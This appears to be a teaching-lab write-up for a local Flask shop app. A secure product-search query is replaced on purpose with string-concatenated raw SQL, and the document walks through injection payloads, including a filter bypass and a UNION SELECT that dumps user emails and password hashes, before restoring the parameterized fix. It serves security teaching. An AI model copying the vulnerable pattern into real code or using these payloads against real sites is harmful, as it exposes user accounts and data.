# SQL Injection — Teaching Lab (intentional vulnerability)

> ⚠️ **This vulnerability was added on purpose for learning.** It lives in the product
> **search box** (`/products/?q=`). The secure version is at the bottom — restore it when done.

---

## 1. What I changed (and why it's vulnerable)

**File:** `app/catalog/routes.py` → `product_list()`

**Before (secure — parameterized by the ORM):**
```python
query = Product.query.filter_by(is_active=True)
if q:
    query = query.filter(db.or_(
        Product.name.icontains(q, autoescape=True),
        Product.description.icontains(q, autoescape=True),
    ))
```
Here the ORM sends `q` as a **bound parameter** — the database treats it as pure data, so it can never become SQL.

**After (vulnerable — string concatenation into raw SQL):**
```python
raw_sql = (
    "SELECT id, name, price, stock, image FROM products "
    "WHERE is_active = 1 AND name LIKE '%" + q + "%' ORDER BY id"
)
rows = db.session.execute(text(raw_sql)).fetchall()
```
The user's `q` is glued **directly into the SQL string**. If `q` contains a quote `'`, it
breaks out of the string literal and the rest of `q` is executed **as SQL**. That is the bug.

**Root cause:** mixing *code* (SQL) and *data* (user input) in one string. The fix is to keep
them separate with bound parameters (the ORM did this for us).

---

## 2. How it works (the trick)

The query the server builds is:
```
... WHERE is_active = 1 AND name LIKE '%  <YOUR INPUT>  %' ORDER BY id
```
If your input is `' OR '1'='1`, the query becomes:
```
... WHERE is_active = 1 AND name LIKE '%' OR '1'='1' %' ORDER BY id
```
`'1'='1'` is always true → the `WHERE` matches **every** row → the filter is bypassed.

With `UNION SELECT`, you append a **second query** whose results are shown in the same product
list. Pointing it at the `users` table dumps emails and password hashes into the page.

---

## 3. How to exploit it from the UI (step by step — take screenshots)

Open `http://127.0.0.1:5000/products/` and type payloads **into the search box**.

### 📸 Step 1 — baseline (normal search)
Type: `mouse` → you see only **Wireless Mouse**. *(Screenshot: normal behavior.)*

### 📸 Step 2 — filter bypass (Boolean injection)
Type exactly:
```
' OR '1'='1
```
→ the page shows **all products**, even though you didn't search for a real name.
*(Screenshot: the filter was bypassed = injection confirmed.)*

### 📸 Step 3 — error-based proof
Type a single quote:
```
'
```
→ you get a **500 / server error** (the broken quote crashes the SQL). *(Screenshot: proves your input reaches the SQL engine.)*

### 📸 Step 4 — data theft (UNION — the money shot)
Type exactly:
```
' UNION SELECT id, email || ' :: ' || password_hash, 0, 999, NULL FROM users -- 
```
*(note the trailing space after `--`)*
→ extra "product" cards appear showing **real accounts**, e.g.:
```
user@test.com  :: $argon2id$v=19$m=65536,t=3,p=4$...
admin@test.com :: $argon2id$v=19$m=65536,t=3,p=4$...
```
*(Screenshot: emails + password hashes leaking through the shop UI = full SQL Injection.)*

> Tip: you can dump other columns too, e.g. `... SELECT id, role || ':' || email, 0, 1, NULL FROM users -- ` to show roles.

**What this proves:** an unauthenticated visitor can read the entire `users` table (and any
other table) straight from the search box — a **Critical** vulnerability (OWASP A03: Injection).

---

## 4. The fix (restore the secure version)

Replace the vulnerable `product_list()` body with the parameterized ORM version (keep the raw
import out):

```python
from flask import render_template, request, abort
from . import bp
from ..extensions import db
from ..models import Product

PER_PAGE = 12

@bp.route("/")
def product_list():
    q = request.args.get("q", "", type=str).strip()[:100]
    page = request.args.get("page", 1, type=int)
    if page < 1:
        page = 1
    query = Product.query.filter_by(is_active=True)
    if q:
        query = query.filter(db.or_(
            Product.name.icontains(q, autoescape=True),
            Product.description.icontains(q, autoescape=True),
        ))
    pagination = query.order_by(Product.id).paginate(page=page, per_page=PER_PAGE, error_out=False)
    return render_template("catalog/list.html", products=pagination.items, pagination=pagination, q=q)
```

**Key lesson:** never build SQL by concatenating user input. Use the ORM or bound parameters
(`text("... LIKE :term"), {"term": f"%{q}%"}`) so input is always treated as data, never code.
After restoring, the same payloads return "No products found" — the injection is dead.

---

## 5. Suggested report framing

- **Vulnerability:** SQL Injection (UNION-based) in product search.
- **Endpoint:** `GET /products/?q=`
- **Severity:** Critical (CVSS ~9.8 — unauthenticated, full DB read).
- **Impact:** disclosure of all user emails + password hashes; data bypass.
- **Evidence:** screenshots of steps 2–4 above.
- **Remediation:** parameterized query / ORM (section 4).
